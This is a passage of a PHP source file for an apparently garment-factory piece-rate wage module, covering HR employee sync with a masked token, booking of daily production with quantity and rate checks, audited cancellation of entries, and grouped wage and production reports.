/* Enough to recognise it, never enough to use it. */
function zp_hr_token_masked(): string {
    $t = zp_hr_token();
    if ($t === '') return '';
    return str_repeat('•', 8) . mb_substr($t, -3);
}

function zp_hr_save_settings(string $url, string $token): array {
    $url = trim($url);
    if ($url !== '' && !preg_match('~^https?://~i', $url))
        return ['ok' => false, 'error' => 'The address must start with http:// or https://'];
    zp_meta_set('hr_url', $url);
    /* A BLANK TOKEN MEANS "LEAVE IT ALONE", not "erase it". The box on
       screen shows a mask, and saving the form with the mask still in it
       must not overwrite the real token with dots. */
    $token = trim($token);
    if ($token !== '' && strpos($token, '•') === false) zp_meta_set('hr_token', $token);
    return ['ok' => true, 'error' => ''];
}

/* Read the list of people out of the HR app.
   Returns ['ok'=>bool, 'rows'=>[['code','name','dept'], ...], 'error'=>string]. */
function zp_hr_fetch(): array {
    if (!zp_hr_configured())
        return ['ok' => false, 'rows' => [], 'error' => 'The HR address and token are not set yet.'];

    $ctx = stream_context_create(['http' => [
        'method'        => 'GET',
        'header'        => "Authorization: Bearer " . zp_hr_token() . "\r\nAccept: application/json\r\n",
        'timeout'       => 120,
        'ignore_errors' => true,          // read the body of a 401 as well, to report it
    ]]);
    $body = @file_get_contents(zp_hr_url(), false, $ctx);
    $code = 0;
    foreach ((array)($http_response_header ?? []) as $h)
        if (preg_match('~^HTTP/\S+\s+(\d{3})~', $h, $m)) $code = (int)$m[1];

    if ($body === false)
        return ['ok' => false, 'rows' => [], 'error' => 'Could not reach the HR app. Check the address, and that this server is allowed to call it.'];
    if ($code >= 400)
        return ['ok' => false, 'rows' => [], 'error' => 'The HR app answered ' . $code
                . ($code === 401 || $code === 403 ? ' — the token was refused.' : '.')];

    $j = json_decode($body, true);
    if (!is_array($j))
        return ['ok' => false, 'rows' => [], 'error' => 'The HR app did not answer with JSON.'];

    /* A BARE ARRAY IS WHAT HIS POWER QUERY EXPECTS — Table.FromRecords on
       the document itself. Some gateways wrap it, so one level of wrapper
       is unwrapped rather than failing on a shape that means the same. */
    $list = $j;
    if (!isset($j[0])) {
        foreach (['data', 'rows', 'employees', 'result', 'records'] as $k)
            if (isset($j[$k]) && is_array($j[$k])) { $list = $j[$k]; break; }
    }
    if (!isset($list[0]) || !is_array($list[0]))
        return ['ok' => false, 'rows' => [], 'error' => 'The HR app answered, but not with a list of employees.'];

    /* ORACLE MAY SHOUT OR WHISPER ITS COLUMN NAMES. EMPNO, empno and EmpNo
       are the same column, and a sync that broke on letter case would be a
       silly way to lose a morning. */
    $pick = function (array $row, array $names) {
        foreach ($row as $k => $v)
            foreach ($names as $n)
                if (strcasecmp(trim((string)$k), $n) === 0) return trim((string)$v);
        return '';
    };

    $rows = [];
    foreach ($list as $r) {
        if (!is_array($r)) continue;
        $code2 = $pick($r, ['EMPNO', 'EMP_NO', 'EMPLOYEE_NO', 'EMP_ID', 'EMPID']);
        $name  = $pick($r, ['ENAME', 'EMP_NAME', 'EMPLOYEE_NAME', 'NAME']);
        $dept  = $pick($r, ['DEPARTMENT', 'DEPT', 'DEPT_NAME', 'DEPTNAME']);
        if ($code2 === '' || $name === '') continue;   // a person with no number is not a person we can track
        $rows[] = ['code' => strtoupper($code2), 'name' => $name, 'dept' => $dept];
    }
    if (!$rows) return ['ok' => false, 'rows' => [], 'error' => 'The HR app answered, but no employee had both a number and a name.'];

    return ['ok' => true, 'rows' => $rows, 'error' => ''];
}

/* WHAT WOULD HAPPEN — worked out and shown BEFORE anything is written.
   Returns four lists, and writes nothing. The screen prints this, he reads
   it, and only then is anything saved. A sync that acts first and reports
   afterwards is a sync nobody trusts twice. */
function zp_hr_plan(array $hrRows): array {
    zp_ensure_schema();
    $mine = [];
    foreach (zp_workers(false) as $w) $mine[strtoupper(trim((string)$w['worker_code']))] = $w;

    $plan = ['add' => [], 'change' => [], 'gone' => [], 'same' => 0];
    $seen = [];

    foreach ($hrRows as $r) {
        $code = strtoupper(trim($r['code']));
        $seen[$code] = true;
        if (!isset($mine[$code])) { $plan['add'][] = $r; continue; }

        $w = $mine[$code];
        $was  = ['name' => trim((string)$w['worker_name']), 'dept' => trim((string)($w['department'] ?? ''))];
        $now  = ['name' => trim($r['name']),                'dept' => trim($r['dept'])];
        $diff = [];
        if ($was['name'] !== $now['name']) $diff['name'] = [$was['name'], $now['name']];
        if ($was['dept'] !== $now['dept']) $diff['dept'] = [$was['dept'], $now['dept']];
        if ($diff) $plan['change'][] = ['id' => (int)$w['id'], 'code' => $code,
                                        'name' => $now['name'], 'dept' => $now['dept'],
                                        'was' => $was, 'diff' => $diff];
        else $plan['same']++;
    }

    /* GONE FROM HR — REPORTED, NEVER TOUCHED. The entry count is carried
       because "they have 40 entries against their name" is what turns this
       from a list into something he can act on. */
    foreach ($mine as $code => $w) {
        if (isset($seen[$code])) continue;
        $n = 0;
        try {
            $s = db()->prepare("SELECT COUNT(*) FROM zp_entries WHERE worker_id=? AND status='active'");
            $s->execute([(int)$w['id']]); $n = (int)$s->fetchColumn();
        } catch (Throwable $e) {}
        /* (string) IS NOT DECORATION. An array key that looks like a number
           IS a number in PHP, so an employee number of "1001" came back out
           of this loop as the integer 1001 — and then compared unequal to
           the string it went in as. Worker codes are text: W001 and 1001
           are the same kind of thing. */
        $plan['gone'][] = ['id' => (int)$w['id'], 'code' => (string)$code,
                           'name' => (string)$w['worker_name'],
                           'dept' => (string)($w['department'] ?? ''),
                           'entries' => $n, 'active' => (int)$w['is_active']];
    }
    return $plan;
}

/* Write the plan. Adds and changes only — nothing is ever removed, and no
   stage allotment is touched. One transaction, like every other import in
   this module: a half-applied sync is worse than none. */
function zp_hr_apply(array $plan): array {
    zp_ensure_schema();
    $added = 0; $changed = 0; $errors = [];

    db()->beginTransaction();
    try {
        foreach ($plan['add'] as $r) {
            $res = zp_save_worker(0, $r['code'], $r['name'], $r['dept'] !== '' ? $r['dept'] : null, 1);
            if (!$res['ok']) { $errors[] = $r['code'] . ' ' . $r['name'] . ' — ' . $res['error']; continue; }
            $added++;
        }
        foreach ($plan['change'] as $c) {
            /* is_active IS READ AND WRITTEN BACK UNCHANGED. HR does not own
               it — he does, from this screen — and a sync that quietly
               reactivated somebody he had switched off would be a fault
               nobody would think to look for. */
            $act = 1;
            try {
                $s = db()->prepare("SELECT is_active FROM zp_workers WHERE id=?");
                $s->execute([$c['id']]); $act = (int)$s->fetchColumn();
            } catch (Throwable $e) {}
            $res = zp_save_worker($c['id'], $c['code'], $c['name'],
                                  $c['dept'] !== '' ? $c['dept'] : null, $act);
            if (!$res['ok']) { $errors[] = $c['code'] . ' — ' . $res['error']; continue; }
            $changed++;
        }
        if ($errors) { db()->rollBack(); return ['ok' => false, 'added' => 0, 'changed' => 0, 'errors' => $errors]; }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'added' => 0, 'changed' => 0, 'errors' => ['Nothing was saved. ' . $e->getMessage()]];
    }
    zp_meta_set('hr_last_sync', date('Y-m-d H:i:s'));
    return ['ok' => true, 'added' => $added, 'changed' => $changed, 'errors' => []];
}

/* ============================================================
   BOOKING THE DAY'S WORK
   ============================================================

   $rows = [ ['item_id','part_id','op_id','worker_id','qty'], ... ]

   NOTHING IS WRITTEN UNTIL EVERY ROW PASSES. A day sheet half-saved is worse
   than one refused: you cannot tell which half went in, and re-entering it
   double-books the half that did.
*/
function zp_book(string $date, array $rows, ?int $userId = null): array {
    zp_ensure_schema();
    $date = trim($date) !== '' ? trim($date) : date('Y-m-d');
    if (!preg_match('/^\d{4}-\d{2}-\d{2}$/', $date)) return ['ok' => false, 'errors' => ['That date is not a real date.'], 'saved' => 0];
    /* A DATE IN THE FUTURE IS ALWAYS A TYPO. Wages cannot be earned tomorrow. */
    if ($date > date('Y-m-d')) return ['ok' => false, 'errors' => ['That date is in the future. Production cannot be booked before it happens.'], 'saved' => 0];

    $lines = [];
    foreach (zp_open_lines() as $l) $lines[(int)$l['item_id']] = $l;
    $prog = zp_progress_map();

    $errors = []; $ready = []; $batch = []; $rateCache = []; $sizeRateCache = []; $tierBatch = [];
    foreach ($rows as $i => $r) {
        $label  = 'Line ' . ($i + 1);
        $itemId = (int)($r['item_id'] ?? 0);
        $partId = (int)($r['part_id'] ?? 0);
        $opId   = (int)($r['op_id'] ?? 0);
        $wid    = (int)($r['worker_id'] ?? 0);
        $qty    = (float)str_replace(',', '', (string)($r['qty'] ?? 0));

        if (!$itemId && !$opId && !$wid && $qty <= 0) continue;      // an untouched blank row
        if (!$itemId)      { $errors[] = "$label: pick the order line."; continue; }
        if (!$opId)        { $errors[] = "$label: pick the operation."; continue; }
        if (!$wid)         { $errors[] = "$label: pick the worker."; continue; }
        if ($qty <= 0)     { $errors[] = "$label: quantity must be more than 0."; continue; }
        if (!isset($lines[$itemId])) { $errors[] = "$label: that order line is no longer switched on for production."; continue; }

        $line = $lines[$itemId];

        /* ============ SET WORK — a job done to the whole set ============
           Folding, bagging, boxing. It belongs to no part, so everything
           below about parts is skipped and a much simpler set of rules
           applies: the operation must be one this line really has, and the
           ceiling is the ORDER QUANTITY. Not what the parts have reached —
           folding and bagging happen as parts arrive, and making the floor
           wait for the slowest part would be wrong.

           op_kind travels with the row because zp_part_ops, zp_set_ops and
           zp_line_set_ops each number from 1, so the id alone stopped being
           unique the moment set work existed. */
        $kind = (string)($r['op_kind'] ?? 'part');
        if ($kind === 'set' || $kind === 'line') {
            $work = zp_line_set_work($itemId, (int)$line['product_id'], zp_line_size_id($line));
            $found = null;
            foreach ($work as $w) if ((int)$w['id'] === $opId && $w['kind'] === $kind) { $found = $w; break; }
            if (!$found) { $errors[] = "$label: that set job is not on this order line any more."; continue; }

            $wSt = db()->prepare("SELECT * FROM zp_workers WHERE id=? AND is_active=1");
            $wSt->execute([$wid]);
            if (!$wSt->fetch()) { $errors[] = "$label: that worker is not on the active list."; continue; }

            $key   = $itemId . ':set:' . $kind . ':' . $opId;
            $taken = $batch[$key] ?? 0.0;
            $done  = zp_set_done($prog, $itemId, $found);
            $cap   = ($found['lim'] ?? null) !== null ? min((float)$found['lim'], (float)$line['ordered_qty']) : (float)$line['ordered_qty'];
            $left  = $cap - $done - $taken;
            if ($qty > $left + 0.0001) {
                $num = rtrim(rtrim(number_format(max(0, $left), 2), '0'), '.');
                $errors[] = "$label: only {$num} sets left for {$found['name']} on this order.";
                continue;
            }
            $batch[$key] = $taken + $qty;

            /* An order amendment re-rates by op id, and a set op id is not a
               part op id — so the amendment map is NOT consulted here. The
               rate a set job pays is the one on the line's own list, which
               is exactly where an order-specific rate is typed. */
            $rate = (float)$found['rate'];
            $sid  = (int)$found['stage_id'];
            $ready[] = [
                'entry_date' => $date, 'worker_id' => $wid,
                'proforma_id' => (int)$line['proforma_id'], 'proforma_item_id' => $itemId,
                'product_id' => (int)$line['product_id'],
                /* NO PART. The wage ledger has always allowed this; it is the
                   reason set work needed no change to that table. */
                'part_id' => null,
                'op_id' => $opId, 'op_kind' => $kind,
                'stage_id' => $sid ?: null,
                'stage' => $sid > 0 ? zp_stage_name($sid) : null,
                'qty' => $qty,
                'rate_applied' => $rate, 'amount' => round($qty * $rate, 2),
                'note' => mb_substr(trim((string)($r['note'] ?? '')), 0, 255) ?: null,
                'created_by' => $userId,
            ];
            continue;
        }

        $opSt = db()->prepare("SELECT o.*, p.part_name FROM zp_part_ops o
                               JOIN zp_parts p ON p.id = o.part_id
                               WHERE o.id=? AND o.is_active=1");
        $opSt->execute([$opId]);
        $op = $opSt->fetch();
        if (!$op) { $errors[] = "$label: that operation no longer exists, or has been switched off."; continue; }
        if ($partId <= 0) $partId = (int)$op['part_id'];
        if ($partId !== (int)$op['part_id']) { $errors[] = "$label: that operation belongs to a different part."; continue; }
        /* THIS ORDER'S OWN LIST (owner, 26 Nov 2026): an operation skipped for
           this order or line takes no new work; an extra one belongs to its own
           order (and line) and nowhere else. */
        $lpf = (int)$line['proforma_id'];
        if (zp_op_skipped($lpf, $itemId, $opId)) { $errors[] = "$label: {$op['operation_name']} is skipped for this order — nothing is booked on it."; continue; }
        if (!empty($op['only_proforma_id']) && ((int)$op['only_proforma_id'] !== $lpf || ((int)$op['only_item_id'] !== 0 && (int)$op['only_item_id'] !== $itemId))) {
            $errors[] = "$label: {$op['operation_name']} was added for another order and cannot be booked on this one."; continue;
        }

        /* the part must actually be on the product this line makes */
        $onProd = false;
        foreach (zp_product_parts((int)$line['product_id']) as $pp) if ((int)$pp['id'] === $partId) { $onProd = true; break; }
        if (!$onProd) { $errors[] = "$label: \"{$op['part_name']}\" is not a part of {$line['product_name']}."; continue; }

        $wSt = db()->prepare("SELECT * FROM zp_workers WHERE id=? AND is_active=1");
        $wSt->execute([$wid]);
        if (!$wSt->fetch()) { $errors[] = "$label: that worker is not on the active list."; continue; }

        /* ROWS EARLIER IN THIS SAME SAVE COUNT AGAINST THIS ONE. Two lines for
           the same operation must add up against one allowance, or the sheet
           can book twice what exists by splitting it in half. */
        $key   = $itemId . ':' . $partId . ':' . $opId;
        $taken = $batch[$key] ?? 0.0;
        $left  = zp_remaining($line, $partId, $opId, (string)$op['stage'], $prog) - $taken;

        /* cutting is open: what it shows as left is the plan, not a limit */
        $lim = zp_op_limit($opId);
        if ((!zp_is_cutting((string)$op['stage']) || $lim !== null) && $qty > $left + 0.0001) {
            $num = rtrim(rtrim(number_format(max(0, $left), 2), '0'), '.');
            $feed = zp_is_cutting($op['stage']) ? null : zp_stage_feeder($partId, (string)$op['stage'], $itemId);
            $why = $lim !== null
                 ? 'it was added for ' . rtrim(rtrim(number_format($lim, 2), '0'), '.') . ' pieces only (change it on Order rates)'
                 : ($feed
                   ? "{$op['stage']} cannot go past what has been through every {$feed['name']} operation"
                   : "only {$num} have been cut, and you cannot stitch more than was cut");
            $errors[] = "$label: only {$num} left for {$op['operation_name']} on \"{$op['part_name']}\" — {$why}.";
            continue;
        }
        $batch[$key] = $taken + $qty;

        $pfid = (int)$line['proforma_id'];
        /* the line's own rate first, then the order's (owner, 26 Nov 2026) */
        if (!isset($rateCache[$pfid . ':' . $itemId])) $rateCache[$pfid . ':' . $itemId] = zp_line_rate_map($pfid, $itemId);
        /* the size rates belong to the PRODUCT, not the order, so they are
           cached per product — several orders of the same product share one
           lookup instead of one each */
        $prodId = (int)$line['product_id'];
        if (!isset($sizeRateCache[$prodId])) $sizeRateCache[$prodId] = zp_op_rate_map($prodId);
        $rate = zp_rate_for($opId, (float)$op['rate'], $rateCache[$pfid . ':' . $itemId],
                            $sizeRateCache[$prodId], zp_line_size_id($line));
        /* A SPLIT RATE (26 Nov 2026): priced by where the running count stands —
           pieces already booked, plus earlier rows of this same sheet. A row
           that crosses a step is booked as two entries, one at each rate. */
        $pieces = [[$qty, $rate]];
        if (($tier = zp_tiers_for($pfid, $itemId, $opId)) !== null) {
            $sk = $tier[0] === 'line' ? "L$itemId:$opId" : "O$pfid:$opId";
            $pieces = zp_tier_split($tier[1], zp_scope_done($prog, $pfid, $itemId, $opId, $tier[0]) + ($tierBatch[$sk] ?? 0.0), $qty);
            $tierBatch[$sk] = ($tierBatch[$sk] ?? 0.0) + $qty;
        }

        foreach ($pieces as [$pq, $rate]) $ready[] = [
            'entry_date' => $date, 'worker_id' => $wid,
            'proforma_id' => $pfid, 'proforma_item_id' => $itemId,
            'product_id' => (int)$line['product_id'], 'part_id' => $partId,
            /* the id is what the wage is filed under; the name rides along so a
               report can print it without a join, and both come from the SAME
               operation row so they can never drift apart */
            'op_id' => $opId,
            'stage_id' => (int)($op['stage_id'] ?: zp_stage_id_for((string)$op['stage'])),
            'stage' => (string)$op['stage'], 'qty' => $pq,
            /* FROZEN HERE, FOR GOOD. Change the rate tomorrow and this wage
               stays exactly what was paid today. */
            'rate_applied' => $rate, 'amount' => round($pq * $rate, 2),
            'note' => mb_substr(trim((string)($r['note'] ?? '')), 0, 255) ?: null,
            'created_by' => $userId,
        ];
    }

    if ($errors) return ['ok' => false, 'errors' => $errors, 'saved' => 0];
    if (!$ready)  return ['ok' => false, 'errors' => ['Nothing to save — fill in at least one line.'], 'saved' => 0];

    db()->beginTransaction();
    try {
        $ins = db()->prepare("INSERT INTO zp_entries
            (entry_date, worker_id, proforma_id, proforma_item_id, product_id, part_id, op_id, op_kind,
             stage_id, stage, qty, rate_applied, amount, note, created_by)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)");
        foreach ($ready as $e) {
            $ins->execute([$e['entry_date'], $e['worker_id'], $e['proforma_id'], $e['proforma_item_id'],
                           $e['product_id'], $e['part_id'], $e['op_id'], $e['op_kind'] ?? 'part',
                           $e['stage_id'], $e['stage'], $e['qty'],
                           $e['rate_applied'], $e['amount'], $e['note'], $e['created_by']]);
        }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'errors' => ['Nothing was saved — the database refused the sheet. ' . $e->getMessage()], 'saved' => 0];
    }
    return ['ok' => true, 'errors' => [], 'saved' => count($ready),
            'amount' => round(array_sum(array_column($ready, 'amount')), 2)];
}

/* A CORRECTION IS VISIBLE, NEVER INVISIBLE. The row stays, marked cancelled,
   with who did it and why. Deleting it would make the day's total change with
   nothing to explain it. */
function zp_cancel_entry(int $id, string $reason, ?int $userId = null): array {
    zp_ensure_schema();
    $reason = trim($reason);
    if ($reason === '') return ['ok' => false, 'error' => 'Give a reason — a correction with no reason cannot be checked later.'];
    $st = db()->prepare("SELECT * FROM zp_entries WHERE id=?");
    $st->execute([$id]);
    $e = $st->fetch();
    if (!$e) return ['ok' => false, 'error' => 'That entry no longer exists.'];
    if ($e['status'] !== 'active') return ['ok' => false, 'error' => 'That entry was already cancelled.'];

    /* STITCHING STANDS ON CUTTING. Cancelling a cutting entry that stitching
       has already been booked against would leave stitched pieces that were
       never cut — a number that can never be made true again. */
    /* Compared with the BIGGEST single later operation, not all of them added
       together (owner, 21 Nov 2026): Overlock 600 + Hem 500 on 900 cut means
       the cut can come down to 600, not that nothing can be corrected. */
    $it = (int)$e['proforma_item_id']; $pt = (int)$e['part_id'];
    $qn = fn($v) => rtrim(rtrim(number_format($v, 2), '0'), '.');
    if (zp_is_cutting((string)$e['stage']) && ($e['op_kind'] ?? 'part') === 'part') {
        $prog = zp_progress_map();
        $cut  = (float)($prog['stage'][$it][$pt]['cut'] ?? 0);
        $most = 0.0; $what = '';
        foreach (zp_part_stage_ops($pt, $it) as $i => $sg) {
            if ($i === 0) continue;
            foreach ($sg['ops'] as $oid) { $d = (float)($prog['op'][$it][$pt][$oid] ?? 0); if ($d > $most) { $most = $d; $what = $sg['name']; } }
        }
        if ($cut - (float)$e['qty'] < $most - 0.0001) {
            return ['ok' => false, 'error' => "Cannot cancel this cutting entry — " . $qn($most) . " pieces have already been through {$what}, and without it only " . $qn(max(0, $cut - (float)$e['qty'])) . " would be cut. Cancel or reduce the {$what} first."];
        }
    }
    /* SETS MADE STAND ON FINISHED PARTS (owner, 22 Nov 2026): a part already
       taken into Make Sets from this line cannot be un-finished under it. */
    if (($e['op_kind'] ?? 'part') === 'part' && $pt > 0) {
        $used = zp_sets_used($it, $pt);
        if ($used > 0.0001) {
            $prog = $prog ?? zp_progress_map();
            $ops = array_map(fn($o) => (int)$o['id'], zp_line_ops($it, $pt));
            $fin = zp_stage_through($prog, $it, $pt, $ops);
            $prog2 = $prog; $prog2['op'][$it][$pt][(int)$e['op_id']] = (float)($prog2['op'][$it][$pt][(int)$e['op_id']] ?? 0) - (float)$e['qty'];
            $fin2 = zp_stage_through($prog2, $it, $pt, $ops);
            if ($fin2 < $used - 0.0001 && $fin2 < $fin - 0.0001)
                return ['ok' => false, 'error' => 'Cannot cancel this entry — ' . $qn($used) . ' of these pieces were already made into sets. Cancel those sets on Make Sets first.'];
        }
    }
    if (!zp_is_cutting((string)$e['stage']) && ($e['op_kind'] ?? 'part') === 'part') {
        /* THE SAME FOR A LATER STAGE: Stitching cannot drop below what has
           already been packed from it. */
        $all = zp_part_stage_ops($pt, $it); $me = zp_stage_pos((string)$e['stage']);
        $next = null;
        if ($me !== null) foreach ($all as $i => $sg) if ($i > $me) { $next = $sg; break; }
        if ($next && !empty($all[$me]['ops'])) {
            $prog = zp_progress_map();
            $before = zp_stage_through($prog, $it, $pt, $all[$me]['ops']);
            $prog['op'][$it][$pt][(int)$e['op_id']] = (float)($prog['op'][$it][$pt][(int)$e['op_id']] ?? 0) - (float)$e['qty'];
            $through = zp_stage_through($prog, $it, $pt, $all[$me]['ops']);
            $most = 0.0;
            foreach ($next['ops'] as $oid) $most = max($most, (float)($prog['op'][$it][$pt][$oid] ?? 0));
            /* refused only when this cancel lowers the stage BELOW what went on
               from it — not for an op that is not the bottleneck */
            if ($through < $most - 0.0001 && $through < $before - 0.0001) {
                return ['ok' => false, 'error' => "Cannot cancel this entry — " . $qn($most) . " pieces have already gone on to {$next['name']} from it. Cancel or reduce the {$next['name']} first."];
            }
        }
    }

    db()->prepare("UPDATE zp_entries SET status='cancelled', cancelled_by=?, cancelled_at=NOW(), cancel_reason=? WHERE id=?")
        ->execute([$userId, mb_substr($reason, 0, 255), $id]);
    return ['ok' => true, 'error' => ''];
}

/* The day's entries, newest first, with every name already joined on. */
function zp_entries(array $filter = [], int $limit = 300): array {
    zp_ensure_schema();
    $sql = "SELECT e.*, w.worker_name, w.worker_code, p.name product_name,
                   pt.part_name, o.operation_name, pf.pi_no
            FROM zp_entries e
            LEFT JOIN zp_workers w  ON w.id  = e.worker_id
            LEFT JOIN products  p   ON p.id  = e.product_id
            LEFT JOIN zp_parts  pt  ON pt.id = e.part_id
            LEFT JOIN zp_part_ops o ON o.id  = e.op_id
            LEFT JOIN proforma_invoices pf ON pf.id = e.proforma_id
            WHERE 1=1";
    /* LEFT JOIN, not INNER, on every one of those.
       An entry whose operation was later removed used to VANISH from the list
       while its wage still counted in the total — a report that did not add up
       and gave no clue why. */
    $p = [];
    if (!empty($filter['date']))      { $sql .= " AND e.entry_date = ?";  $p[] = $filter['date']; }
    if (!empty($filter['from']))      { $sql .= " AND e.entry_date >= ?"; $p[] = $filter['from']; }
    if (!empty($filter['to']))        { $sql .= " AND e.entry_date <= ?"; $p[] = $filter['to']; }
    if (!empty($filter['worker_id'])) { $sql .= " AND e.worker_id = ?";   $p[] = (int)$filter['worker_id']; }
    if (!empty($filter['status']))    { $sql .= " AND e.status = ?";      $p[] = $filter['status']; }
    $sql .= " ORDER BY e.entry_date DESC, e.id DESC LIMIT " . (int)$limit;
    try { $st = db()->prepare($sql); $st->execute($p); return $st->fetchAll(); } catch (Throwable $e) { return []; }
}

/* ============================================================
   REPORTING
   ============================================================

   EVERY FIGURE ON EVERY REPORT COMES FROM THE SAME LEDGER, filtered the same
   way: status='active'. That is the one decision, made once. A report that
   counted cancelled rows and a dashboard that did not would disagree about the
   wage bill, and nobody would be able to say which was right.

   All of these are ONE grouped query each. The old module asked per row and ran
   hundreds of queries to draw one table. */

function zp_range(?string $from, ?string $to): array {
    $to   = ($to   && preg_match('/^\d{4}-\d{2}-\d{2}$/', $to))   ? $to   : date('Y-m-d');
    $from = ($from && preg_match('/^\d{4}-\d{2}-\d{2}$/', $from)) ? $from : date('Y-m-d', strtotime('-29 days'));
    /* A BACKWARDS RANGE IS A TYPO, NOT A QUESTION. Swapped rather than returning
       nothing, because an empty report reads as "no production happened". */
    if ($from > $to) { $t = $from; $from = $to; $to = $t; }
    return [$from, $to];
}

/* [stage => qty], plus 'wage' and 'entries'. */
function zp_totals(string $from, string $to): array {
    zp_ensure_schema();
    $out = ['wage' => 0.0, 'entries' => 0, 'qty' => 0.0];
    foreach (zp_stages() as $s) $out[$s] = 0.0;
    try {
        $st = db()->prepare("SELECT stage, SUM(qty) q, SUM(amount) amt, COUNT(*) n
                             FROM zp_entries WHERE status='active' AND entry_date BETWEEN ? AND ?
                             GROUP BY stage");
        $st->execute([$from, $to]);
        foreach ($st->fetchAll() as $r) {
            $out[$r['stage']] = (float)$r['q'];
            $out['wage']    += (float)$r['amt'];
            $out['entries'] += (int)$r['n'];
            $out['qty']     += (float)$r['q'];
        }
    } catch (Throwable $e) {}
    return $out;
}

/* One row per DAY in the range, including days with nothing on them.
   A missing day is information — a gap in the line means the floor stopped —
   and leaving it out of the series would draw a smooth line over a shutdown. */
function zp_daily(string $from, string $to): array {
    zp_ensure_schema();
    $days = [];
    for ($d = $from; $d <= $to; $d = date('Y-m-d', strtotime($d . ' +1 day'))) {
        $days[$d] = ['date' => $d, 'qty' => 0.0, 'wage' => 0.0];
        foreach (zp_stages() as $s) $days[$d][$s] = 0.0;
        if (count($days) > 400) break;                 // a range nobody meant
    }
    try {
        $st = db()->prepare("SELECT entry_date, stage, SUM(qty) q, SUM(amount) amt
                             FROM zp_entries WHERE status='active' AND entry_date BETWEEN ? AND ?
                             GROUP BY entry_date, stage");
        $st->execute([$from, $to]);
        foreach ($st->fetchAll() as $r) {
            $d = $r['entry_date'];
            if (!isset($days[$d])) continue;
            $days[$d][$r['stage']] = (float)$r['q'];
            $days[$d]['qty']  += (float)$r['q'];
            $days[$d]['wage'] += (float)$r['amt'];
        }
    } catch (Throwable $e) {}
    return array_values($days);
}

function zp_by_worker(string $from, string $to): array {
    zp_ensure_schema();
    try {
        $st = db()->prepare("SELECT e.worker_id, w.worker_code, w.worker_name, w.department,
                                    COUNT(*) entries, SUM(e.qty) qty, SUM(e.amount) wage,
                                    COUNT(DISTINCT e.entry_date) days
                             FROM zp_entries e LEFT JOIN zp_workers w ON w.id = e.worker_id
                             WHERE e.status='active' AND e.entry_date BETWEEN ? AND ?
                             GROUP BY e.worker_id, w.worker_code, w.worker_name, w.department
                             ORDER BY wage DESC");
        $st->execute([$from, $to]);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

/* DEPARTMENT-WISE WAGE COST — asked for directly: "in future I would ask daily
   wages cost by each department as we have 6 different production floors".
   The department lives on the WORKER, so this is where it comes from. A worker
   with no department is grouped as "(no department)" rather than dropped —
   dropping them would make the parts not add up to the whole. */
function zp_by_department(string $from, string $to): array {
    zp_ensure_schema();
    try {
        $st = db()->prepare("SELECT COALESCE(NULLIF(TRIM(w.department),''),'(no department)') dept,
                                    COUNT(DISTINCT e.worker_id) workers, SUM(e.qty) qty, SUM(e.amount) wage
                             FROM zp_entries e LEFT JOIN zp_workers w ON w.id = e.worker_id
                             WHERE e.status='active' AND e.entry_date BETWEEN ? AND ?
                             GROUP BY dept ORDER BY wage DESC");
        $st->execute([$from, $to]);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

function zp_by_product(string $from, string $to): array {
    zp_ensure_schema();
    try {
        $st = db()->prepare("SELECT e.product_id, p.name product_name,
                                    SUM(e.qty) qty, SUM(e.amount) wage, COUNT(*) entries
                             FROM zp_entries e LEFT JOIN products p ON p.id = e.product_id
                             WHERE e.status='active' AND e.entry_date BETWEEN ? AND ?
                             GROUP BY e.product_id, p.name ORDER BY wage DESC");
        $st->execute([$from, $to]);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

function zp_by_operation(string $from, string $to): array {
    zp_ensure_schema();
    try {
        /* LEFT JOIN, so an entry whose operation was later removed still shows.
           An INNER JOIN would hide the row while its wage stayed in the total —
           a report that does not add up and gives no clue why. */
        $st = db()->prepare("SELECT e.op_id, e.stage,
                                    COALESCE(pt.part_name,'(removed part)') part_name,
                                    COALESCE(o.operation_name,'(removed operation)') operation_name,
                                    SUM(e.qty) qty, SUM(e.amount) wage
                             FROM zp_entries e
                             LEFT JOIN zp_part_ops o ON o.id = e.op_id
                             LEFT JOIN zp_parts pt   ON pt.id = e.part_id
                             WHERE e.status='active' AND e.entry_date BETWEEN ? AND ?
                             GROUP BY e.op_id, e.stage, pt.part_name, o.operation_name
                             ORDER BY wage DESC");
        $st->execute([$from, $to]);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

/* ONE ORDER LINE, STAGE BY STAGE (owner, 22 Nov 2026: "each stage and
   overall"). For every active stage the line's parts go through:
       need = pieces of those parts the order needs
       done = pieces that have been through EVERY operation of that stage
              (capped at need) — the same "through every operation" rule the
              booking limits use, so this report and the entry screen agree.
   'behind' names the slowest part at the earliest stage still open. */
/* sets made per order line, from Make Sets credited to that line (active only) */
function zp_sets_made_map(bool $fresh = false): array {
    static $m = null;
    if ($m !== null && !$fresh) return $m;
    $m = [];
    try {
        foreach (db()->query("SELECT proforma_item_id, SUM(sets_made) q FROM zp_assembly WHERE status='active' AND proforma_item_id IS NOT NULL GROUP BY proforma_item_id")->fetchAll() as $r)
            $m[(int)$r['proforma_item_id']] = (float)$r['q'];
    } catch (Throwable $e) {}
    return $m;
}
function zp_line_flow(array $l, array $prog): array {
    $st = []; $worst = null; $noSize = false; $over = []; $pp = [];
    $it = (int)$l['item_id'];
    foreach (zp_product_parts((int)$l['product_id']) as $p) {
        $pt = (int)$p['id'];
        $need = zp_pieces_needed($l, $pt);
        if ($need === ZP_NO_SIZE) { $noSize = true; continue; }
        if ($need <= 0) continue;
        foreach (zp_part_stage_ops($pt, $it) as $pos => $sg) {
            /* EXTRA: more booked on an operation than this line needs — allowed for
               cutting since 22 Nov 2026, so it is INFORMATION, not an error */
            foreach ($sg['ops'] as $oid) {
                $d = (float)($prog['op'][$it][$pt][$oid] ?? 0);
                if ($d > $need + 0.0001) $over[$p['part_name'] . ' (' . $sg['name'] . ')'] = max($over[$p['part_name'] . ' (' . $sg['name'] . ')'] ?? 0, $d - $need);
            }
            $thr = min(zp_stage_through($prog, $it, $pt, $sg['ops']), $need);
            /* each part on its own too (owner, 22 Nov 2026: "why PILLOW (Cutting)
               for the duvet?") — a set line adds its parts together, so the
               screen also shows them one by one */
            $pp[$pos][(string)$p['part_name']] = [$need, $thr];
